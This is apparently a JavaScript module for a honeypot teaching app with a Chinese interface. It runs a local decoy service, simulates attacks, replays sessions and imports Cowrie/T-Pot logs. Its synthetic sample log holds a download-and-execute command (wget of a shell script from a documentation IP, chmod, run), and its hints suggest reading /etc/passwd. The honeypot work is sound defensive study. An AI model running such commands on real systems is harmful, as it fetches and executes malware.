/* 蜜罐實驗室：開關蜜罐（只限本機／虛擬機隔離網路）、自己扮演駭客、模擬攻擊、即時紀錄與連線重播、統計分析、匯入 Cowrie／T-Pot 紀錄。 */
(function (global) {
  'use strict';
  const { h } = global.UI;
  const P = global.Platform;
  const UI = global.UI;
  const App = global.App;

  const SRC = { local: '🍯 本機蜜罐', sim: '🎯 模擬攻擊', cowrie: '🐄 Cowrie 匯入', tpot: '🍯 T-Pot 匯入', demo: '📦 虛擬範例' };
  const SVC = { ssh: 'SSH', telnet: 'Telnet', http: '網站', ftp: 'FTP', rdp: '遠端桌面', mysql: 'MySQL' };
  const KIND = { connect: '連線', login: '登入', command: '指令', download: '下載', request: '網頁請求', scan: '掃描' };
  const TACTIC = {
    '暴力破解密碼': '一直換帳號密碼試，猜中就進來。防法：不用預設／簡單密碼、改用金鑰登入、限制嘗試次數（fail2ban）。',
    '偵察系統': '進來後先看這台機器是什麼（uname、whoami、cat /etc/passwd、CPU 幾核），決定要不要挖礦或當跳板。',
    '下載惡意程式': '用 wget／curl 從駭客的主機下載木馬或殭屍程式。蜜罐只記下網址，不會真的下載。',
    '挖礦程式': '偷用你的 CPU 挖加密貨幣（xmrig），電腦會變慢、電費變高。',
    '植入後門／常駐': '加 SSH 金鑰、排程工作、新帳號，讓自己下次可以直接回來。',
    '清除痕跡': '清掉指令紀錄、刪除系統日誌，讓管理員查不到。',
    '提升權限／執行': '把下載的檔案改成可以執行（chmod +x）、用 busybox 或 sudo 取得更高權限。',
    '掃描內網': '用 nmap、ping 找同一個網路裡的其他電腦，準備橫向移動——這就是蜜罐一定要隔離的原因。',
    '管理頁面暴力破解': '找 wp-login、phpMyAdmin、路由器管理頁，猜帳號密碼。',
    '竊取設定檔': '找 .env、.git、wp-config、備份檔，裡面常有資料庫密碼與 API 金鑰。',
    'SQL 注入': '在網址或表單裡塞 SQL 語法，想直接讀出資料庫內容。',
    '路徑穿越': '用 ../../ 想讀取網站以外的系統檔案（/etc/passwd）。',
    'XSS 跨站腳本': '塞 <script> 想讓其他使用者的瀏覽器執行駭客的程式。',
    '遠端執行指令': '利用漏洞讓伺服器直接執行指令（cmd=、;wget）。',
    '攻擊路由器／IoT': '專打家用路由器、網路攝影機的已知漏洞（GPON、HNAP、boaform），Mirai 殭屍網路最愛。',
    '一般掃描': '先看看這個網址有沒有網站、是什麼伺服器，屬於大量自動掃描。',
    '其他指令': '沒有歸類的指令。',
  };
  const HP = global.HoneyInfo = { SRC, SVC, KIND, TACTIC };

  const Page = {
    async render(main, arg) {
      this._arg = arg || {};
      const tabs = [];
      if (P.desktop) tabs.push(['control', '🍯 蜜罐開關']);
      tabs.push(['sim', '🎯 模擬攻擊'], ['live', '📡 即時紀錄'], ['stats', '📊 統計分析'], ['import', '📥 匯入 Cowrie／T-Pot'], ['guide', '📖 架設教學']);
      await App.subtabs(this, main, tabs, this._arg.sub || (P.desktop ? 'control' : 'sim'), this._arg);
    },
    leave() { this.stopTimers(); },
    stopTimers() { clearInterval(this._t); this._t = 0; },
    onDrop(paths) { if (/\.json(\.gz)?$/i.test(paths[0])) { this.show('import').then(() => this.importPath(paths[0])); return true; } return false; },

    // ------------------------------------------------------------ 蜜罐開關
    async control(body) {
      const st = await P.get('honey_status');
      const bind = h('select', { disabled: !st.can_edit }, st.binds.map((b) => h('option', { value: b.ip, selected: b.ip === (st.running ? st.bind : st.options.bind) }, b.ip + '　' + b.name + (b.kind === 'vm' && !b.up ? '（未啟用）' : ''))));
      const why = h('div', { class: 'small muted' });
      const setWhy = () => { const b = st.binds.find((x) => x.ip === bind.value); why.textContent = b ? b.why : ''; };
      bind.onchange = setWhy; setWhy();
      const ports = {};
      const auto = h('input', { type: 'checkbox', checked: !!st.options.autostart, disabled: !st.can_edit });
      App.card(body, null, h('div', { class: 'row-flex' },
        h('div', { class: 'guard-led ' + (st.running ? 'on' : '') }), h('div', { class: 'grow' }, h('b', {}, st.running ? '蜜罐執行中：' + st.bind : '蜜罐已停止'),
          h('div', { class: 'small muted' }, st.running ? '開始時間 ' + new Date(st.since * 1000).toLocaleString('zh-TW') + '・連線 ' + st.conns + ' 次' : '開啟後，假的服務會在下面的連接埠等「駭客」上門。')),
        st.can_edit ? (st.running ? h('button', { id: 'btnHoneyStop', onclick: async () => { await P.api('honey_stop').catch(App.err); this.show('control'); } }, '⏹ 停止蜜罐')
          : h('button', { class: 'primary big', id: 'btnHoneyStart', onclick: async () => {
            try {
              const r = await P.api('honey_start', { bind: bind.value, ports, autostart: auto.checked });
              const errs = Object.values(r.errors || {});
              UI.toast(errs.length ? '部分服務無法啟動：' + errs.join('；') : '🍯 蜜罐已啟動', errs.length ? 'err' : 'ok');
              this.show('control');
            } catch (e) { App.err(e); }
          } }, '▶ 啟動蜜罐')) : h('span', { class: 'muted' }, '需要「蜜罐」維護權限')),
      h('div', { class: 'form' }, h('label', {}, '聽哪一個網路（為了安全，只能選本機或虛擬機隔離網路）', bind, why), h('label', { class: 'small' }, auto, ' 程式開啟時自動啟動蜜罐')));
      App.card(body, '假的服務', h('table', { class: 'grid' }, h('tr', {}, ['', '服務', '連接埠', '被碰了幾次', '說明'].map((t) => h('th', {}, t))),
        st.services.map((s) => {
          const inp = h('input', { type: 'number', value: s.port || st.options.ports[s.id], min: 1024, max: 65535, disabled: st.running || !st.can_edit, style: { width: '90px' }, onchange: (e) => { ports[s.id] = +e.target.value; } });
          return h('tr', {}, h('td', {}, s.on ? '🟢' : (st.errors[s.id] ? '🔴' : '⚪')), h('td', {}, h('b', {}, s.name)), h('td', {}, inp), h('td', { class: 'num' }, s.hits || ''), h('td', { class: 'small' }, s.desc, st.errors[s.id] ? h('div', { class: 'bad-t' }, st.errors[s.id]) : null));
        })),
        h('p', { class: 'hint small' }, '真實世界的 SSH 是 22 埠；這裡用 2222 這類高位連接埠，不需要系統管理員權限，也不會和電腦本身的服務衝突。'));
      const ip = st.running ? st.bind : bind.value;
      const port = (id) => (st.services.find((s) => s.id === id) || {}).port || st.options.ports[id];
      App.card(body, '😈 自己扮演駭客（從這台電腦連進蜜罐）',
        h('p', { class: 'hint' }, '蜜罐啟動後，打開「終端機」貼上下面的指令，就是在攻擊自己的蜜罐。隨便輸入帳號密碼（試試 root／123456），進去後打 ls、uname -a、cat /etc/passwd、wget http://example.com/x.sh，再到「即時紀錄」看被記下來的樣子。'),
        App.cmd('ssh root@' + ip + ' -p ' + port('ssh'), 'SSH（Windows 11、macOS 內建）。第一次連會問要不要信任主機金鑰，輸入 yes。'),
        App.cmd('telnet ' + ip + ' ' + port('telnet'), 'Telnet（Windows 要先在「開啟或關閉 Windows 功能」勾選 Telnet 用戶端）'),
        App.cmd('ftp ' + ip + ' ' + port('ftp'), 'FTP（macOS 沒有內建 ftp，可以用 FileZilla）'),
        App.cmd('mstsc /v:' + ip + ':' + port('rdp'), '遠端桌面：蜜罐只會記下連線，不會真的出現畫面'),
        h('div', { class: 'acts' }, h('button', { onclick: () => P.openUrl('http://' + ip + ':' + port('http') + '/') }, '🌐 用瀏覽器開假的路由器管理頁'),
          h('button', { onclick: () => P.api('open_terminal', { cmd: 'ssh root@' + ip + ' -p ' + port('ssh') }).catch(App.err) }, '⌨ 開終端機'),
          h('button', { class: 'primary', onclick: () => this.show('live') }, '📡 看即時紀錄')));
    },

    // ------------------------------------------------------------ 模擬攻擊
    async sim(body) {
      const list = await P.get('simulate_list');
      const st = P.desktop ? await P.get('honey_status') : { running: true, local: true };
      const rounds = h('input', { type: 'number', value: 3, min: 1, max: 30, style: { width: '70px' } });
      const out = h('div');
      App.card(body, '🎯 模擬攻擊',
        P.desktop ? h('p', { class: 'hint' }, '用程式扮演來自世界各地的駭客，攻擊「你自己這台電腦上」的蜜罐（從 127.0.1.x 本機位址出發，封包不會離開電腦）。每個來源位址代表一個虛擬國家，畫面上都標示「模擬」。')
          : h('p', { class: 'hint' }, '線上版在瀏覽器裡產生模擬的攻擊紀錄（不會連任何網路），讓你看駭客常用的手法。電腦版可以開真的蜜罐，讓模擬程式真的連進來。'),
        P.desktop && !st.running ? h('div', { class: 'warnbox' }, '蜜罐還沒啟動。', P.can('HONEY', 2) ? h('button', { class: 'small primary', onclick: async () => { try { await P.api('honey_start', {}); UI.toast('🍯 蜜罐已啟動（本機）', 'ok'); this.show('sim'); } catch (e) { App.err(e); } } }, '▶ 用本機啟動蜜罐') : null) : null,
        h('label', { class: 'row-flex' }, '每個情境攻擊 ', rounds, ' 波'),
        h('div', { class: 'quick-grid' }, list.map((s) => h('button', { class: 'qbtn', 'data-sim': s.id, disabled: P.desktop && !st.running, onclick: () => this.runSim(s, +rounds.value, out) }, h('span', { class: 'ic' }, s.icon), h('b', {}, s.name), h('small', {}, s.desc)))), out);
    },
    async runSim(s, rounds, out) {
      const box = h('div', { class: 'card' });
      out.prepend(box);
      try {
        const r = await App.task('simulate', { id: s.id, rounds }, { box, title: s.icon + ' ' + s.name });
        box.append(h('div', { class: (r.errors || []).length ? 'warnbox' : 'okbox' }, '✅ ' + r.scenario + '：完成 ' + r.attacks + ' 波攻擊' + ((r.errors || []).length ? '（' + r.errors.join('；') + '）' : ''),
          h('button', { class: 'small', onclick: () => this.show('live') }, '看即時紀錄'), h('button', { class: 'small', onclick: () => App.go('map') }, '看攻擊地圖')));
      } catch (e) { box.append(h('p', { class: 'err-msg' }, e.message)); }
    },

    // ------------------------------------------------------------ 即時紀錄
    async live(body) {
      const src = h('select', {}, h('option', { value: '' }, '全部來源'), Object.entries(SRC).map(([k, t]) => h('option', { value: k }, t)));
      const q = h('input', { placeholder: '搜尋 IP、帳號、密碼、指令…', class: 'grow' });
      const tbody = h('tbody');
      const cnt = h('span', { class: 'muted small' });
      App.card(body, '📡 即時紀錄（每 1.5 秒更新）', h('div', { class: 'row-flex' }, src, q, cnt),
        h('p', { class: 'hint small' }, '點任何一列可以「重播」那一次連線：駭客照順序做了什麼。'),
        h('div', { class: 'tbl-wrap', style: { maxHeight: '64vh' } }, h('table', { class: 'grid small live' }, h('thead', {}, h('tr', {}, ['時間', '來源', '服務', '類型', '來源 IP', '國家', '帳號／密碼', '指令／網址', '手法'].map((t) => h('th', {}, t)))), tbody)));
      let last = 0, rows = [];
      const row = (e) => h('tr', { class: 'k-' + e.kind + (e.ok ? ' ok' : ''), onclick: () => this.replay(e) }, h('td', {}, e.at.slice(5)), h('td', {}, (SRC[e.source] || e.source).split(' ')[0]), h('td', {}, SVC[e.service] || e.service), h('td', {}, KIND[e.kind] || e.kind),
        h('td', { class: 'mono' }, e.src_ip), h('td', {}, e.country), h('td', { class: 'mono' }, e.kind === 'login' ? e.username + ' / ' + e.password + (e.ok ? ' ✅' : '') : ''), h('td', { class: 'mono cmd', title: e.command }, e.command), h('td', {}, e.tactic ? h('span', { class: 'tac', title: TACTIC[e.tactic] || '' }, e.tactic) : ''));
      const load = async (reset) => {
        if (!tbody.isConnected && !reset) return this.stopTimers();
        if (reset) { last = 0; rows = []; tbody.innerHTML = ''; }
        const list = await P.get('honey_events', { limit: reset ? 300 : 200, source: src.value, q: q.value.trim(), since: last }).catch(() => []);
        if (!list.length) { cnt.textContent = '共 ' + rows.length + ' 筆'; return; }
        last = Math.max(last, ...list.map((e) => e.id));
        rows = list.concat(rows).slice(0, 600);
        const frag = document.createDocumentFragment();
        list.forEach((e) => frag.append(row(e)));
        tbody.prepend(frag);
        while (tbody.children.length > 600) tbody.lastChild.remove();
        if (!reset) UI.$$('tr', tbody).slice(0, list.length).forEach((tr) => tr.classList.add('new'));
        cnt.textContent = '顯示最近 ' + rows.length + ' 筆';
      };
      src.onchange = () => load(true);
      let tm; q.oninput = () => { clearTimeout(tm); tm = setTimeout(() => load(true), 300); };
      await load(true);
      this._t = setInterval(() => load(false), 1500);
    },
    async replay(e) {
      const all = await P.get('honey_events', { limit: 3000, q: e.src_ip });
      const ss = all.filter((x) => x.session === e.session).reverse();
      const box = h('div', { class: 'replay' });
      UI.dialog({ title: '🎬 連線重播：' + e.src_ip + '（' + (e.country || '未知') + '）→ ' + (SVC[e.service] || e.service), width: '760px', body: h('div', {},
        h('p', { class: 'small muted' }, '連線代號 ' + e.session + '・共 ' + ss.length + ' 個事件' + (ss.find((x) => x.client) ? '・用戶端 ' + ss.find((x) => x.client).client : '')), box,
        h('div', { class: 'acts' }, h('button', { class: 'small', onclick: () => play(true) }, '▶ 重新播放'))), buttons: [{ text: '關閉' }] });
      let tok = 0;
      const line = (x) => {
        if (x.kind === 'connect') return h('div', { class: 'rp sys' }, '— ' + x.at + ' 從 ' + x.src_ip + ':' + x.src_port + ' 連進來 —');
        if (x.kind === 'login') return h('div', { class: 'rp ' + (x.ok ? 'ok' : 'bad') }, (x.ok ? '🔓 登入成功 ' : '🔒 登入失敗 ') + x.username + ' / ' + x.password);
        if (x.kind === 'command') return h('div', { class: 'rp cmd' }, h('span', { class: 'ps1' }, 'root@srv-web01:~# '), x.command, h('span', { class: 'tac' }, x.tactic));
        if (x.kind === 'download') return h('div', { class: 'rp bad' }, '⬇ 想下載：' + x.command + '（蜜罐不會真的下載）');
        if (x.kind === 'request') return h('div', { class: 'rp cmd' }, h('span', { class: 'ps1' }, 'HTTP '), x.command, h('span', { class: 'tac' }, x.tactic));
        return h('div', { class: 'rp sys' }, (KIND[x.kind] || x.kind) + ' ' + x.command);
      };
      const play = async (again) => {
        const me = ++tok;
        box.innerHTML = '';
        for (const x of ss) {
          if (me !== tok || !box.isConnected) return;
          box.append(line(x));
          box.scrollTop = box.scrollHeight;
          await new Promise((r) => setTimeout(r, again ? 350 : 260));
        }
        const tacs = [...new Set(ss.map((x) => x.tactic).filter(Boolean))];
        if (tacs.length) box.append(h('div', { class: 'rp-sum' }, h('b', {}, '這次用到的手法：'), h('ul', {}, tacs.map((t) => h('li', {}, h('b', {}, t), '：', TACTIC[t] || '')))));
      };
      play(false);
    },

    // ------------------------------------------------------------ 統計分析
    async stats(body) {
      const src = h('select', {}, h('option', { value: '' }, '全部來源'), Object.entries(SRC).map(([k, t]) => h('option', { value: k }, t)));
      const hrs = h('select', {}, [[0, '全部時間'], [1, '最近 1 小時'], [24, '最近 24 小時'], [168, '最近 7 天']].map(([v, t]) => h('option', { value: v }, t)));
      const out = h('div');
      App.card(body, '📊 統計分析', h('div', { class: 'row-flex' }, src, hrs,
        P.desktop ? h('button', { class: 'small', onclick: async () => { try { const r = await P.api('honey_export', { source: src.value, hours: +hrs.value }); UI.toast('已匯出 ' + r.rows + ' 筆：' + r.path, 'ok'); } catch (e) { App.err(e); } } }, '⬇ 匯出 CSV') : null,
        P.can('HONEY', 2) ? h('button', { class: 'small danger', onclick: async () => { if (!(await UI.confirm('刪除「' + (src.value ? SRC[src.value] : '全部來源') + '」的蜜罐紀錄？', '刪除'))) return; const r = await P.api('honey_clear', { source: src.value }).catch(App.err); if (r) UI.toast('已刪除 ' + r.n + ' 筆', 'ok'); paint(); } }, '🗑 清除紀錄') : null), out);
      const paint = async () => {
        out.innerHTML = '';
        const s = await P.get('honey_stats', { source: src.value, hours: hrs.value });
        const t = s.total;
        if (!t.n) {
          out.append(h('div', { class: 'warnbox' }, '還沒有蜜罐紀錄。可以到「模擬攻擊」打幾波，' + (P.desktop ? '或到「系統 → 虛擬範例」建立範例資料。' : '或載入範例資料：'),
            !P.desktop ? h('button', { class: 'small primary', onclick: async () => { await P.api('demo_events'); paint(); } }, '📦 載入範例攻擊資料') : null));
          return;
        }
        const k = (v, l) => h('div', { class: 'kpi' }, h('b', {}, v), h('small', {}, l));
        out.append(h('div', { class: 'kpis' }, k(t.n, '事件'), k(t.ips, '不同來源 IP'), k(t.logins, '登入嘗試'), k(t.ok, '登入成功（蜜罐故意放行）'), k(t.cmds, '執行的指令'), k(t.dls, '想下載的惡意程式')));
        const g = h('div', { class: 'grid2' });
        const box = (title, el, note) => h('div', { class: 'card' }, h('h3', {}, title), note ? h('p', { class: 'small muted' }, note) : null, el);
        g.append(
          box('🎯 攻擊手法', h('div', { class: 'toplist' }, s.tactics.map((r) => { const d = h('div', { class: 'small muted tl-desc', style: { display: 'none', margin: '2px 0 8px' } }, TACTIC[r.k] || ''); return h('div', {}, h('div', { class: 'tl', title: TACTIC[r.k] || '', style: { cursor: 'pointer' }, onclick: () => { d.style.display = d.style.display === 'none' ? '' : 'none'; } }, h('span', { class: 'k' }, r.k), App.bar(r.n, s.tactics[0].n), h('b', {}, r.n)), d); })), (matchMedia('(hover: none)').matches ? '點一下手法可以看說明' : '把滑鼠移到手法上，或點一下，可以看說明')),
          box('🌍 來源國家', App.topList(s.countries.slice(0, 12).map((c) => ({ k: c.country || c.cc, n: c.n }))), '「模擬」「範例」是教學用的虛擬位址'),
          box('👤 最常被猜的帳號', App.topList(s.users)), box('🔑 最常被猜的密碼', App.topList(s.passwords), '你的密碼如果在這裡面，請馬上換掉'),
          box('⌨ 最常見的指令', App.topList(s.commands.slice(0, 10))), box('🌐 網站掃描的網址', App.topList(s.paths.slice(0, 10))),
          box('🧭 服務', App.topList(s.services.map((r) => ({ k: SVC[r.k] || r.k, n: r.n })))), box('📍 最活躍的來源 IP', App.topList(s.ips.slice(0, 10).map((r) => ({ k: r.k + '　' + (r.country || ''), n: r.n })))));
        out.append(g);
        const hs = s.hours.slice().reverse();
        const mx = Math.max(1, ...hs.map((x) => x.n));
        out.append(h('div', { class: 'card' }, h('h3', {}, '⏱ 每小時事件數'), h('div', { class: 'hbars' }, hs.map((x) => h('div', { class: 'hb', title: x.k + '：' + x.n }, h('i', { style: { height: Math.max(2, (x.n * 100) / mx) + '%' } }), h('small', {}, x.k.slice(6, 8)))))));
      };
      src.onchange = paint; hrs.onchange = paint;
      await paint();
    },

    // ------------------------------------------------------------ 匯入
    async import(body, arg) {
      const kind = h('select', {}, h('option', { value: 'cowrie' }, 'Cowrie（Docker 單獨架設）'), h('option', { value: 'tpot' }, 'T-Pot 裡的 Cowrie'));
      this._kind = kind;
      this._out = h('div');
      const pick = P.desktop ? h('button', { class: 'primary', onclick: async () => { const r = await P.pickFiles('cowrie', false); if (r.length) this.importPath(r[0]); } }, '📂 選擇 cowrie.json')
        : h('label', { class: 'btn primary' }, '📂 選擇 cowrie.json', h('input', { type: 'file', accept: '.json,.log,.txt', class: 'hide', onchange: async (e) => { const f = e.target.files[0]; if (!f) return; this.importText(await f.text(), f.name); } }));
      let sample = '';
      if (P.desktop) { try { const c = await P.get('company'); sample = (c.out_dir || c.default_out) + '\\虛擬範例\\cowrie-範例.json'; } catch (e) { /* 沒權限就不顯示 */ } }
      App.card(body, '📥 匯入 Cowrie／T-Pot 的紀錄',
        h('p', { class: 'hint' }, '在虛擬機或雲端 VPS 架好 Cowrie／T-Pot 之後，把它的 cowrie.json（每行一筆 JSON）帶回來分析：帳號密碼排行、指令、手法、來源國家、連線重播。'),
        h('div', { class: 'row-flex' }, '紀錄來自 ', kind, pick, sample ? h('button', { onclick: () => this.importPath(sample) }, '📦 匯入範例檔') : null,
          !P.desktop ? h('button', { onclick: () => this.importText(sampleCowrie(), 'cowrie-範例.json') }, '📦 匯入範例檔') : null),
        h('p', { class: 'hint small' }, P.desktop ? '也可以直接把 cowrie.json 拖進視窗。支援 .json 與壓縮過的 .json.gz。' : '檔案只在你的瀏覽器裡解析，不會上傳到任何地方。'),
        h('h3', {}, '怎麼把 cowrie.json 拿出來？'),
        App.cmd('docker cp cowrie:/cowrie/cowrie-git/var/log/cowrie/cowrie.json ./cowrie.json', 'Docker 單獨跑的 Cowrie（容器名稱 cowrie）'),
        App.cmd('sudo cp ~/tpotce/data/cowrie/log/cowrie.json ~/cowrie.json', 'T-Pot（再用 scp 或共用資料夾複製到這台電腦）'),
        App.cmd('scp -P 64295 user@<VPS的IP>:~/cowrie.json .', '從雲端 T-Pot 下載（T-Pot 的 SSH 管理埠是 64295）'),
        this._out);
      if (arg && arg.path) this.importPath(arg.path);
    },
    async importPath(path) {
      try {
        const r = await P.api('honey_import', { path, source: this._kind ? this._kind.value : 'cowrie' });
        this.imported(r);
      } catch (e) { App.err(e); }
    },
    async importText(text, name) {
      try { const r = await P.api('honey_import_text', { text, source: this._kind ? this._kind.value : 'cowrie' }); this.imported(r, name); } catch (e) { App.err(e); }
    },
    imported(r) {
      const out = this._out;
      out.innerHTML = '';
      out.append(h('div', { class: 'okbox' }, '✅ 匯入 ' + r.imported + ' 筆事件、' + r.sessions + ' 次連線' + (r.bad ? '（' + r.bad + ' 行看不懂已略過）' : ''),
        h('button', { class: 'small', onclick: () => this.show('stats') }, '看統計'), h('button', { class: 'small', onclick: () => App.go('map') }, '看攻擊地圖')),
        r.unknown_ips && P.desktop ? h('div', { class: 'warnbox' }, '有 ' + r.unknown_ips + ' 個真實的外部 IP 還不知道是哪個國家。要查的話，會把這些 IP（只有 IP）送到免費的 ip-api.com 查詢。',
          h('button', { class: 'small', onclick: async () => { try { const g = await P.api('honey_geo'); UI.toast('查到 ' + g.found + '／' + g.asked + ' 個 IP 的國家', 'ok'); } catch (e) { App.err(e); } } }, '🌍 查詢國家')) : null);
    },

    // ------------------------------------------------------------ 架設教學（規格書整理）
    guide(body) { global.App.pages.learn.honeypotGuide(body); },
  };

  /** 線上版用的 Cowrie 範例（RFC 5737 文件專用 IP） */
  function sampleCowrie() {
    const L = [];
    const t0 = Date.now() - 3 * 3600e3;
    const ips = ['198.51.100.7', '198.51.100.23', '203.0.113.5', '203.0.113.19', '198.51.100.88'];
    ips.forEach((ip, i) => {
      const s = 'a1b2c3' + i;
      let t = t0 + i * 900e3;
      const ev = (o) => L.push(JSON.stringify(Object.assign({ session: s, src_ip: ip, src_port: 40000 + i, dst_port: 2222, timestamp: new Date((t += 2000)).toISOString(), sensor: 'cowrie-vm' }, o)));
      ev({ eventid: 'cowrie.session.connect', protocol: 'ssh' });
      ev({ eventid: 'cowrie.client.version', version: "SSH-2.0-libssh2_1.9.0" });
      ['123456', 'admin', 'root'].forEach((p, k) => ev({ eventid: k < 2 ? 'cowrie.login.failed' : 'cowrie.login.success', username: 'root', password: p }));
      ['uname -a', 'cat /proc/cpuinfo | grep name | wc -l', 'cd /tmp && wget http://203.0.113.66/bins/x86.sh && chmod +x x86.sh && ./x86.sh'].forEach((c) => ev({ eventid: 'cowrie.command.input', input: c }));
      ev({ eventid: 'cowrie.session.file_download', url: 'http://203.0.113.66/bins/x86.sh' });
    });
    return L.join('\n');
  }
  App.register('honey', Page);
})(window);
